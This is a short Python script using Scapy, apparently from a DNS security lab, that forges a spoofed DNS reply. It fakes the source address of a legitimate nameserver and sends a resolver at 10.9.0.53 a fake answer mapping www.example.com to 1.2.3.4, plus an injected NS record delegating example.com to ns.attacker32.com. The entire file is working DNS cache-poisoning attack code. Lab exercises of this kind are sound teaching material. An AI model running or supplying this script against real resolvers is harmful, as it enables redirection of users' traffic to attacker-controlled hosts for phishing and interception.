#!/usr/bin/env python3
from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send

# Domain and host being spoofed
name = 'www.example.com'
domain = 'example.com'
ns = 'ns.attacker32.com'

# DNS question section
Qdsec = DNSQR(qname=name)

# DNS answer (A record)
Anssec = DNSRR(
    rrname=name,
    type='A',
    rdata='1.2.3.4',
    ttl=259200
)

# DNS authority section (NS record)
NSsec = DNSRR(
    rrname=domain,
    type='NS',
    rdata=ns,
    ttl=259200
)

# DNS header
dns = DNS(
    id=0xAAAA,
    aa=1,
    rd=1,
    qr=1,
    qdcount=1,
    ancount=1,
    nscount=1,
    arcount=0,
    qd=Qdsec,
    an=Anssec,
    ns=NSsec
)

# IP + UDP layers
ip = IP(
    dst='10.9.0.53',          
    src='199.43.135.53'       
)

udp = UDP(
    dport=33333,              
    sport=53,                 
    chksum=0
)


reply = ip / udp / dns


send(reply)
